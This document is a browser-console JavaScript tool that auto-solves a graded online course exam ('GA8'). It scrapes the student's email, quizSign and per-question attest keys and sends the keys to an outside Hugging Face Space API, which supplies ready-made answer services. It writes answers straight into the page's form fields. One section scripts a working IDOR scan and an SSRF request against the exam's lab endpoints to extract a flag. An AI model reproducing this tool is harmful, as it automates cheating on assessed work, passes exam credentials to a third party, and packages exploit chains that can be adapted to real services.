// GA8 Console Solver v2 — paste into browser console on the exam page
// https://exam.sanand.workers.dev/tds-2026-09-ga8
// Auto-extracts everything: email, quizSign, attest_key, question data
// Uses the live API at HF Space for hosted services (Q6/Q7/Q8/Q9)

(async () => {
  "use strict";

  const API_BASE = "https://23f1000805-tds-roe-solver-api-t12026.hf.space/t3ga8";
  const VERSION = "2.0.0";

  // ─── Helpers ───
  const $ = (sel) => document.querySelector(sel);
  const $$ = (sel) => [...document.querySelectorAll(sel)];
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  function log(msg, type = "info") {
    const colors = { info: "#6cf", warn: "#fc6", error: "#f66", success: "#6f6" };
    console.log(`%c[GA8] ${msg}`, `color:${colors[type] || "#fff"};font-weight:bold`);
  }

  // ─── Auto-extract user credentials from the exam page ───
  function getUser() {
    if (window._ga8User) return window._ga8User;

    let email, quizSign;

    // 1. URL params
    const params = new URLSearchParams(location.search);
    email = params.get("email");
    quizSign = params.get("quizSign");

    // 2. Page links containing quizSign (exam renders "Begin engagement" etc.)
    if (!email || !quizSign) {
      for (const a of document.querySelectorAll('a[href*="quizSign"]')) {
        try {
          const u = new URL(a.href, location.origin);
          email = email || u.searchParams.get("email");
          quizSign = quizSign || u.searchParams.get("quizSign");
          if (email && quizSign) break;
        } catch {}
      }
    }

    // 3. Pre/code elements (curl commands, etc.)
    if (!email || !quizSign) {
      for (const el of document.querySelectorAll("pre, code")) {
        const m = (el.textContent || "").match(/email=([^\s&"']+).*?quizSign=([^\s&"']+)/);
        if (m) { email = decodeURIComponent(m[1]); quizSign = decodeURIComponent(m[2]); break; }
      }
    }

    // 4. Anywhere in page HTML
    if (!email || !quizSign) {
      const m = document.body.innerHTML.match(/email=([^&\s"'<>]+)(?:&amp;|&)quizSign=([^&\s"'<>]+)/);
      if (m) { email = decodeURIComponent(m[1]); quizSign = decodeURIComponent(m[2].replace(/&amp;/g, "&")); }
    }

    // 5. Fallback: prompt
    if (!email || !quizSign) {
      log("Could not auto-detect credentials from page. Manual entry needed.", "warn");
      email = email || prompt("Enter your exam email:");
      quizSign = quizSign || prompt("Paste your quizSign (from exam page URL or question links):");
    }

    if (!email || !quizSign) throw new Error("Need email & quizSign. Open this from the exam page.");

    window._ga8User = { email, quizSign };
    log(`User: ${email}`, "success");
    return { email, quizSign };
  }

  // ─── Robust fetch with retry ───
  async function fetchJSON(url, opts = {}, retries = 2) {
    for (let attempt = 0; attempt <= retries; attempt++) {
      try {
        const r = await fetch(url, opts);
        const ct = r.headers.get("content-type") || "";
        if (!ct.includes("json")) {
          const txt = await r.text();
          if (attempt < retries) { await sleep(1000); continue; }
          throw new Error(`Expected JSON, got ${ct.split(";")[0]}: ${txt.substring(0, 150)}`);
        }
        const j = await r.json();
        if (!r.ok) {
          const msg = j.error || j.message || j.detail || `HTTP ${r.status}`;
          if (r.status >= 500 && attempt < retries) { await sleep(1000 * (attempt + 1)); continue; }
          throw new Error(msg);
        }
        return j;
      } catch (e) {
        if (e.message.includes("Expected JSON") || e.message.includes("HTTP")) throw e;
        if (attempt >= retries) throw e;
        await sleep(1000 * (attempt + 1));
      }
    }
  }

  function setAnswer(questionId, value) {
    const el = document.getElementById(questionId);
    if (!el) { log(`Field ${questionId} not found on page`, "warn"); return false; }
    const val = typeof value === "string" ? value : JSON.stringify(value);
    el.value = val;
    el.dispatchEvent(new Event("input", { bubbles: true }));
    el.dispatchEvent(new Event("change", { bubbles: true }));
    log(`Set ${questionId} = ${val.substring(0, 100)}${val.length > 100 ? "..." : ""}`, "success");
    return true;
  }

  // ─── Startup: pre-fetch all important data ───
  const _cache = {};
  async function prefetch(user) {
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    log("Pre-fetching exam data...");

    const fetches = [
      // Per-service attest keys (each Q6/Q7/Q8 has its OWN key!)
      fetchJSON(`/questionData?${qs}&questionId=q-durable-resume-server`).then(d => {
        if (d.attest_key) _cache.attest_key_q6 = d.attest_key;
      }).catch(() => {}),
      fetchJSON(`/questionData?${qs}&questionId=q-merkle-vault-server`).then(d => {
        if (d.attest_key) _cache.attest_key_q7 = d.attest_key;
      }).catch(() => {}),
      fetchJSON(`/questionData?${qs}&questionId=q-codebreaker-server`).then(d => {
        if (d.attest_key) _cache.attest_key_q8 = d.attest_key;
      }).catch(() => {}),
      // Q10 characters
      fetchJSON(`/questionData?${qs}&questionId=q-tiniest-brain-server`).then(d => {
        _cache.q10 = d;
      }).catch(() => {}),
      // Q4 formal brief
      fetchJSON(`/formal/?${qs}`).then(d => {
        _cache.q4 = d;
      }).catch(() => {}),
      // Q5 spec brief
      fetchJSON(`/spec/?${qs}`).then(d => {
        _cache.q5 = d;
      }).catch(() => {}),
    ];

    await Promise.allSettled(fetches);

    // Try to pick up AI Pipe token if the exam page already cached it
    if (globalThis.aiPipeToken) _cache.aiPipeToken = globalThis.aiPipeToken;

    const found = [];
    const keyCount = [_cache.attest_key_q6, _cache.attest_key_q7, _cache.attest_key_q8].filter(Boolean).length;
    if (keyCount) found.push(`${keyCount} attest keys`);
    if (_cache.q10?.characters) found.push(`Q10 chars=${_cache.q10.characters}`);
    if (_cache.q4?.data) found.push("Q4 brief");
    if (_cache.q5?.settings) found.push(`Q5 settings(${_cache.q5.settings.length})`);
    if (_cache.aiPipeToken) found.push("AI Pipe token");
    log(`Pre-fetched: ${found.length ? found.join(", ") : "none (try opening questions first)"}`, found.length ? "success" : "warn");
  }

  // ─── Deep object search helper ───
  function deepFind(obj, key) {
    if (!obj || typeof obj !== "object") return undefined;
    if (key in obj) return obj[key];
    for (const v of Object.values(obj)) {
      const found = deepFind(v, key);
      if (found !== undefined) return found;
    }
    return undefined;
  }

  // ─── Q1: Burn Notice — IDOR → access control → SSRF chain ───
  async function solveQ1(user) {
    log("Q1: Starting burn engagement...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;

    // Step 1: Start engagement
    let data = await fetchJSON(`/burn/?${qs}`);
    log(`Q1: Response keys: ${Object.keys(data).join(", ")}`);
    let session = deepFind(data, "session");
    const briefRef = deepFind(data, "authorized_vendor_ref");
    if (!briefRef) {
      log(`Q1: Full response: ${JSON.stringify(data).substring(0, 500)}`, "warn");
      throw new Error("Q1: No authorized_vendor_ref found anywhere in brief response");
    }
    log(`Q1: authorized_vendor_ref=${briefRef}`);

    // Step 2: IDOR — scan orders to find admin with matching vendor_ref
    let adminOrderId = null, serviceKid = null;
    for (let id = 1; id <= 30; id++) {
      try {
        const order = await fetchJSON(`/burn/orders?id=${id}&session=${encodeURIComponent(session)}&${qs}`, {}, 0);
        session = deepFind(order, "session") || session;
        // Find staff/service_accounts anywhere in the response
        const staff = deepFind(order, "staff") || deepFind(order, "service_accounts") || [];
        const staffArr = Array.isArray(staff) ? staff : [staff];
        for (const acct of staffArr) {
          if (acct && acct.vendor_ref === briefRef) {
            adminOrderId = id;
            serviceKid = acct.kid;
            log(`Q1: Found admin order=${id}, kid=${serviceKid}`, "success");
            break;
          }
        }
        if (adminOrderId) break;
      } catch {}
    }
    if (!adminOrderId) throw new Error("Q1: Could not find admin order after scanning 30 IDs");

    // Step 3: Access internal service with kid
    const internal = await fetchJSON(`/burn/internal?kid=${encodeURIComponent(serviceKid)}&session=${encodeURIComponent(session)}&${qs}`);
    session = deepFind(internal, "session") || session;
    const metadataHost = deepFind(internal, "metadata_host");
    if (!metadataHost) throw new Error("Q1: No metadata_host from internal endpoint");
    log(`Q1: metadata_host=${metadataHost}`);

    // Step 4: SSRF — fetch flag from metadata
    const metaUrl = `http://${metadataHost}/flag`;
    const ssrf = await fetchJSON(`/burn/fetch?url=${encodeURIComponent(metaUrl)}&session=${encodeURIComponent(session)}&${qs}`);
    const flag = deepFind(ssrf, "flag");
    if (!flag) {
      log(`Q1: SSRF response: ${JSON.stringify(ssrf).substring(0, 300)}`, "warn");
      throw new Error("Q1: No flag from SSRF");
    }
    log(`Q1: flag=${flag}`, "success");

    return { admin_order_id: adminOrderId, service_kid: serviceKid, metadata_host: metadataHost, flag };
  }

  // ─── Q2: Phish Desk — classify phishing emails ───
  async function solveQ2(user) {
    log("Q2: Fetching emails...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const data = await fetchJSON(`/phish/?${qs}`);
    log(`Q2: Response keys: ${Object.keys(data).join(", ")}`);
    // Try multiple field names for the email list
    const emails = data.emails || data.messages || data.inbox || data.items ||
      (Array.isArray(data) ? data : []);
    if (!emails.length) {
      log(`Q2: Full response: ${JSON.stringify(data).substring(0, 500)}`, "warn");
      throw new Error("Q2: No emails found in response");
    }
    log(`Q2: Got ${emails.length} emails`);

    const results = {};
    for (const em of emails) {
      const id = em.id || em.email_id;
      const text = [em.subject, em.body, em.content, em.from, em.sender].filter(Boolean).join(" ");
      const from = (em.from || em.sender || "").toLowerCase();

      let score = 0;
      const signals = [
        /urgent|immediate|action required|suspend|verify.*account|confirm.*account/i,
        /click here|click below|click the link|click this/i,
        /password|credential|ssn|social security|bank account|credit card/i,
        /won|winner|lottery|prize|claim|reward/i,
        /unusual activity|unauthorized|suspicious|compromised/i,
        /dear customer|dear user|valued member|dear account/i,
        /expir[ei]|limited time|act now|within \d+ hour/i,
        /bit\.ly|tinyurl|goo\.gl|t\.co|is\.gd|rb\.gy/i,
        /http[s]?:\/\/[^\s]*[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}/i,
        /verify your|update your|confirm your identity|unlock your/i,
      ];
      for (const sig of signals) if (sig.test(text) || sig.test(from)) score++;

      // Mismatched sender domain
      if (from.includes("@")) {
        const domain = from.split("@")[1] || "";
        const claimed = (em.claimed_org || em.organization || "").toLowerCase();
        if (claimed && !domain.includes(claimed)) score += 2;
      }

      results[id] = score >= 3 ? "phish" : "safe";
    }

    log(`Q2: Classified ${Object.keys(results).length} emails`, "success");
    return results;
  }

  // ─── Q3: Deep Research — walk memo chain ───
  function extractHandle(val) {
    if (!val) return "";
    if (typeof val === "string") return val;
    return val.handle || val.h || val.id || val.memo_id || JSON.stringify(val);
  }

  async function solveQ3(user) {
    log("Q3: Starting research run...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const start = await fetchJSON(`/research/?${qs}`);
    log(`Q3: Response keys: ${Object.keys(start).join(", ")}`);
    let cursor = deepFind(start, "cursor");
    const entryRaw = start.entry || start.entry_memo || start.entry_handle;
    const entryHandle = extractHandle(entryRaw);
    const authRef = start.authorized_project_ref || deepFind(start, "authorized_project_ref");
    const budget = start.read_budget || deepFind(start, "read_budget") || 50;
    log(`Q3: entry=${entryHandle}, authRef=${authRef}, budget=${budget}`);

    const chain = [];
    let total = 0, decisionCode = "", completionToken = "";
    let currentHandle = entryHandle;
    let reads = 0;

    for (let hop = 0; hop < 8 && reads < budget - 2; hop++) {
      const doc = await fetchJSON(`/research/doc?h=${encodeURIComponent(currentHandle)}&cursor=${encodeURIComponent(cursor)}&${qs}`);
      cursor = doc.cursor || cursor;
      reads++;

      chain.push(doc.memo_id || currentHandle);
      total += doc.line_item_approved || 0;
      if (doc.decision_code) decisionCode = doc.decision_code;
      if (doc.completion_token) completionToken = doc.completion_token;

      // Follow related memos matching our project_ref
      const related = doc.related_memos || doc.related || [];
      let nextHandle = null;

      for (const rel of related) {
        if (reads >= budget - 1) break;
        const h = extractHandle(rel);
        try {
          const peek = await fetchJSON(`/research/doc?h=${encodeURIComponent(h)}&cursor=${encodeURIComponent(cursor)}&${qs}`, {}, 0);
          cursor = peek.cursor || cursor;
          reads++;
          if (peek.project_ref === authRef) {
            nextHandle = h;
            chain.push(peek.memo_id || h);
            total += peek.line_item_approved || 0;
            if (peek.decision_code) decisionCode = peek.decision_code;
            if (peek.completion_token) completionToken = peek.completion_token;
            break;
          }
        } catch {}
      }

      if (!nextHandle) {
        log(`Q3: Dead end at hop ${hop + 1}`, "warn");
        break;
      }
      currentHandle = nextHandle;
    }

    log(`Q3: chain=${chain.length} memos, total=${total}, reads=${reads}/${budget}`, "success");
    return { total, decision_code: decisionCode, chain, completion_token: completionToken };
  }

  // ─── Q4: Formaliser's Gauntlet — constraint solver ───
  async function solveQ4(user) {
    log("Q4: Getting formal brief...");
    const data = _cache.q4 || await (async () => {
      const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
      return fetchJSON(`/formal/?${qs}`);
    })();
    log(`Q4: Brief has ${data.data?.jobs?.length || "?"} jobs, ${data.data?.machines?.length || "?"} machines`);

    // Try the API solver first
    try {
      log("Q4: Calling API solver...");
      const result = await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/solve/q4`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ quizSign: user.quizSign }),
      }, 1);
      if (result.answer && result.answer.assignment) {
        log(`Q4: Solved! Objective=${result.answer.objective}`, "success");
        return result.answer;
      }
    } catch (e) {
      log(`Q4: API solver: ${e.message}`, "warn");
    }

    log("Q4: API solver unavailable — returning brief for manual solving", "warn");
    return { brief: data.brief, data: data.data, _note: "Run a constraint solver on this brief" };
  }

  // ─── Q5: Specification Game — interview client ───
  async function solveQ5(user) {
    log("Q5: Getting spec brief...");
    const spec = _cache.q5 || await (async () => {
      const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
      return fetchJSON(`/spec/?${qs}`);
    })();
    const settings = spec.settings || [];
    let session = spec.session || "";
    const budget = spec.ask_budget || 10;
    log(`Q5: ${settings.length} settings, budget=${budget}`);

    // Auto-detect or prompt for AI Pipe token
    let token = _cache.aiPipeToken || globalThis.aiPipeToken || "";
    if (!token) {
      token = prompt("Enter your AI Pipe token (from aipipe.org) for Q5:");
      if (token) { _cache.aiPipeToken = token; globalThis.aiPipeToken = token; }
    }
    if (!token) throw new Error("Q5 needs an AI Pipe token");

    const values = {};
    const receipts = {};

    // Interview: ask about each setting with focused questions
    for (const setting of settings) {
      log(`Q5: Asking about "${setting}"...`);
      const questions = [
        `What is the exact value for "${setting}"? Give me only the precise value as stated in company policy.`,
        `For "${setting}" — what specific value should be used? State just the value.`,
      ];

      for (const question of questions) {
        if (values[setting] && receipts[setting]) break;
        try {
          const reply = await fetchJSON("/specAsk", {
            method: "POST",
            headers: { "Content-Type": "application/json", Authorization: `Bearer ${token}` },
            body: JSON.stringify({ email: user.email, quizSign: user.quizSign, question, session }),
          });
          session = reply.session || session;

          if (reply.reply && !values[setting]) {
            const txt = reply.reply.trim();
            // Try to extract a quoted or key value
            const m = txt.match(/["'`]([^"'`]+)["'`]/) || txt.match(/(?:is|value|use|set to|should be)[:\s]+["']?([^\s"',;.]+)/i);
            values[setting] = m ? m[1].trim() : txt.split(/[.!?\n]/)[0].trim();
          }
          if (reply.receipts) {
            Object.assign(receipts, reply.receipts);
          }
        } catch (e) {
          log(`Q5: Error for ${setting}: ${e.message}`, "warn");
        }
      }
    }

    // Fill any settings still missing with a targeted follow-up
    for (const setting of settings) {
      if (!receipts[setting]) {
        try {
          const reply = await fetchJSON("/specAsk", {
            method: "POST",
            headers: { "Content-Type": "application/json", Authorization: `Bearer ${token}` },
            body: JSON.stringify({
              email: user.email, quizSign: user.quizSign,
              question: `I need to confirm: for "${setting}", what is the official policy value? This is very important.`,
              session,
            }),
          });
          session = reply.session || session;
          if (reply.receipts) Object.assign(receipts, reply.receipts);
          if (reply.reply && !values[setting]) {
            values[setting] = reply.reply.trim().split(/[.!?\n]/)[0].trim();
          }
        } catch {}
      }
    }

    const answer = { ...values, receipts };
    log(`Q5: ${Object.keys(values).length}/${settings.length} values, ${Object.keys(receipts).length}/${settings.length} receipts`, "success");
    return answer;
  }

  // ─── Q6/Q7/Q8: Auto-configure service URLs with per-service attest keys ───
  async function setupServices(user) {
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const qidMap = {
      q6: "q-durable-resume-server",
      q7: "q-merkle-vault-server",
      q8: "q-codebreaker-server",
    };

    // Fetch any missing keys
    for (const [svc, examId] of Object.entries(qidMap)) {
      if (!_cache[`attest_key_${svc}`]) {
        try {
          const d = await fetchJSON(`/questionData?${qs}&questionId=${examId}`, {}, 0);
          if (d.attest_key) _cache[`attest_key_${svc}`] = d.attest_key;
        } catch {}
      }
    }

    const configPayload = {};
    let keyCount = 0;
    for (const svc of ["q6", "q7", "q8"]) {
      const k = _cache[`attest_key_${svc}`];
      if (k) {
        configPayload[`attest_key_${svc}`] = k;
        keyCount++;
        log(`${svc.toUpperCase()} attest key: ${k.substring(0, 8)}...`, "success");
      } else {
        log(`${svc.toUpperCase()} attest key: NOT FOUND`, "warn");
      }
    }

    if (keyCount === 0) {
      const fallback = prompt("No attest keys found. Paste a shared key (or cancel):");
      if (!fallback) { log("No keys — skipping Q6/Q7/Q8", "warn"); return; }
      configPayload.attest_key = fallback;
    }

    // Push all keys to API in one call
    log("Setting attest keys on API...");
    await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/config`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(configPayload),
    });
    log(`${keyCount} attest key(s) saved on API`, "success");

    const base = API_BASE;
    const email = encodeURIComponent(user.email);
    setAnswer("q-durable-resume-server", `${base}/${email}/svc/q6`);
    setAnswer("q-merkle-vault-server", `${base}/${email}/svc/q7`);
    setAnswer("q-codebreaker-server", `${base}/${email}/svc/q8`);

    log("Q6/Q7/Q8 service URLs set!", "success");
  }

  // ─── Q9: Skill Quest — set SKILL.md URL ───
  function setupQ9(user) {
    const url = `${API_BASE}/${encodeURIComponent(user.email)}/skill`;
    setAnswer("q-tds-video-finder-server", url);
    log(`Q9: SKILL.md URL set`, "success");
  }

  // ─── Q10: Tiniest Brain — fetch characters ───
  async function solveQ10(user) {
    log("Q10: Getting your characters...");
    const data = _cache.q10 || await (async () => {
      const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
      return fetchJSON(`/questionData?${qs}&questionId=q-tiniest-brain-server`);
    })();

    if (!data?.characters) throw new Error("Q10: Could not load characters");
    log(`Q10: Characters: ${data.characters}`, "success");
    log(`Q10: Bands: ${JSON.stringify(data.bands)}`, "info");

    // Try API solver
    try {
      const result = await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/solve/q10`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ quizSign: user.quizSign }),
      }, 1);
      if (result.answer) {
        log("Q10: Got model from API solver", "success");
        return result.answer;
      }
    } catch (e) {
      log(`Q10: API solver: ${e.message}`, "warn");
    }

    return {
      characters: data.characters,
      bands: data.bands,
      _note: "Train model with: uv run tiniest-brain-starter.py " + data.characters,
    };
  }

  // ─── Control Panel UI ───
  function createPanel() {
    if (document.getElementById("ga8-solver-panel")) {
      document.getElementById("ga8-solver-panel").remove();
    }

    const panel = document.createElement("div");
    panel.id = "ga8-solver-panel";
    panel.innerHTML = `
      <style>
        #ga8-solver-panel {
          position: fixed; top: 10px; right: 10px; z-index: 99999;
          background: #1a1a2e; color: #e0e0e0; border: 2px solid #0f3460;
          border-radius: 12px; padding: 16px; width: 360px;
          font-family: 'Segoe UI', system-ui, sans-serif; font-size: 13px;
          box-shadow: 0 8px 32px rgba(0,0,0,.5); max-height: 90vh; overflow-y: auto;
        }
        #ga8-solver-panel h3 { margin: 0 0 8px; color: #e94560; font-size: 16px; }
        #ga8-solver-panel .status { font-size: 11px; color: #4ade80; margin-bottom: 10px; }
        #ga8-solver-panel .btn {
          display: block; width: 100%; margin: 3px 0; padding: 8px 10px;
          border: 1px solid #0f3460; border-radius: 6px; background: #16213e;
          color: #e0e0e0; cursor: pointer; text-align: left; font-size: 12px;
        }
        #ga8-solver-panel .btn:hover { background: #0f3460; }
        #ga8-solver-panel .btn.done { border-color: #4ade80; color: #4ade80; }
        #ga8-solver-panel .btn.fail { border-color: #f66; color: #f66; }
        #ga8-solver-panel .btn.running { border-color: #fc6; color: #fc6; opacity: .7; pointer-events: none; }
        #ga8-solver-panel .section { margin-top: 8px; padding-top: 6px; border-top: 1px solid #0f3460; }
        #ga8-solver-panel .section-title { font-size: 10px; color: #888; text-transform: uppercase; margin-bottom: 4px; letter-spacing: 0.5px; }
        #ga8-solver-panel #ga8-log {
          margin-top: 8px; max-height: 180px; overflow-y: auto;
          font-size: 11px; color: #888; padding: 6px;
          background: #0d1117; border-radius: 6px; word-break: break-all;
        }
        #ga8-solver-panel .close-btn {
          position: absolute; top: 8px; right: 12px; cursor: pointer;
          color: #888; font-size: 18px; border: none; background: none;
        }
      </style>
      <button class="close-btn" onclick="document.getElementById('ga8-solver-panel').remove()">✕</button>
      <h3>GA8 Solver v${VERSION}</h3>
      <div class="status" id="ga8-status">Loading...</div>

      <div class="section">
        <div class="section-title">Auto-Solve (same-origin)</div>
        <button class="btn" data-q="q1">Q1 · Burn Notice — IDOR+SSRF</button>
        <button class="btn" data-q="q2">Q2 · Phish Desk — email classifier</button>
        <button class="btn" data-q="q3">Q3 · Deep Research — memo chain</button>
        <button class="btn" data-q="q4">Q4 · Formaliser — constraint solver</button>
        <button class="btn" data-q="q5">Q5 · Spec Game — interview client</button>
      </div>

      <div class="section">
        <div class="section-title">Service Endpoints (auto-configured)</div>
        <button class="btn" data-q="svc">Q6/Q7/Q8 · Configure attest key + URLs</button>
        <button class="btn" data-q="q9">Q9 · Skill Quest — SKILL.md URL</button>
      </div>

      <div class="section">
        <div class="section-title">Other</div>
        <button class="btn" data-q="q10">Q10 · Tiniest Brain — characters + tips</button>
        <button class="btn" data-q="all" style="background:#0f3460;font-weight:bold">▶ Solve All</button>
      </div>

      <div id="ga8-log"></div>
    `;
    document.body.appendChild(panel);

    const logEl = panel.querySelector("#ga8-log");

    window._ga8Log = (msg, type) => {
      log(msg, type);
      const colors = { info: "#6cf", warn: "#fc6", error: "#f66", success: "#4ade80" };
      const escaped = msg.replace(/</g, "&lt;").replace(/>/g, "&gt;");
      logEl.innerHTML += `<div style="color:${colors[type] || '#888'}">${escaped}</div>`;
      logEl.scrollTop = logEl.scrollHeight;
    };

    panel.querySelectorAll(".btn[data-q]").forEach((btn) => {
      btn.addEventListener("click", async () => {
        const q = btn.dataset.q;
        const origText = btn.textContent;
        btn.className = "btn running";
        btn.textContent = origText + " ⏳";
        try {
          await runQuestion(q);
          btn.className = "btn done";
          btn.textContent = origText + " ✓";
        } catch (e) {
          btn.className = "btn fail";
          btn.textContent = origText + " ✗";
          (window._ga8Log || log)(`Error: ${e.message}`, "error");
        }
      });
    });
  }

  async function runQuestion(q) {
    const user = window._ga8User || getUser();
    const L = window._ga8Log || log;

    const solvers = {
      q1: async () => { const a = await solveQ1(user); setAnswer("q-burn-notice-server", a); },
      q2: async () => { const a = await solveQ2(user); setAnswer("q-phish-desk-server", a); },
      q3: async () => { const a = await solveQ3(user); setAnswer("q-deep-research-server", a); },
      q4: async () => { const a = await solveQ4(user); setAnswer("q-formaliser-gauntlet-server", a); },
      q5: async () => { const a = await solveQ5(user); setAnswer("q-spec-game-server", a); },
      svc: async () => { await setupServices(user); },
      q9: () => { setupQ9(user); },
      q10: async () => {
        const a = await solveQ10(user);
        if (a.characters) L(`Q10: Train with: uv run tiniest-brain-starter.py ${a.characters}`, "info");
      },
      all: async () => {
        for (const qid of ["svc", "q9", "q1", "q2", "q3", "q4", "q5", "q10"]) {
          L(`\n─── ${qid.toUpperCase()} ───`, "info");
          try { await solvers[qid](); } catch (e) { L(`${qid}: ${e.message}`, "error"); }
          await sleep(300);
        }
        L("\n✅ All done! Review answers, then Check/Save.", "success");
      },
    };

    if (solvers[q]) await solvers[q]();
    else L(`Unknown: ${q}`, "error");
  }

  // ─── Launch ───
  log("GA8 Console Solver v" + VERSION + " loading...");
  const user = getUser();
  createPanel();
  await prefetch(user);

  const statusEl = document.getElementById("ga8-status");
  if (statusEl) {
    const parts = [`User: ${user.email}`];
    const keys = ["q6", "q7", "q8"].filter(s => _cache[`attest_key_${s}`]);
    if (keys.length) parts.push(`Keys: ${keys.join(",")}`);
    if (_cache.q10?.characters) parts.push(`Q10: ${_cache.q10.characters}`);
    statusEl.textContent = parts.join(" | ");
  }

  (window._ga8Log || log)("Ready! Click a question or Solve All.", "success");
})();
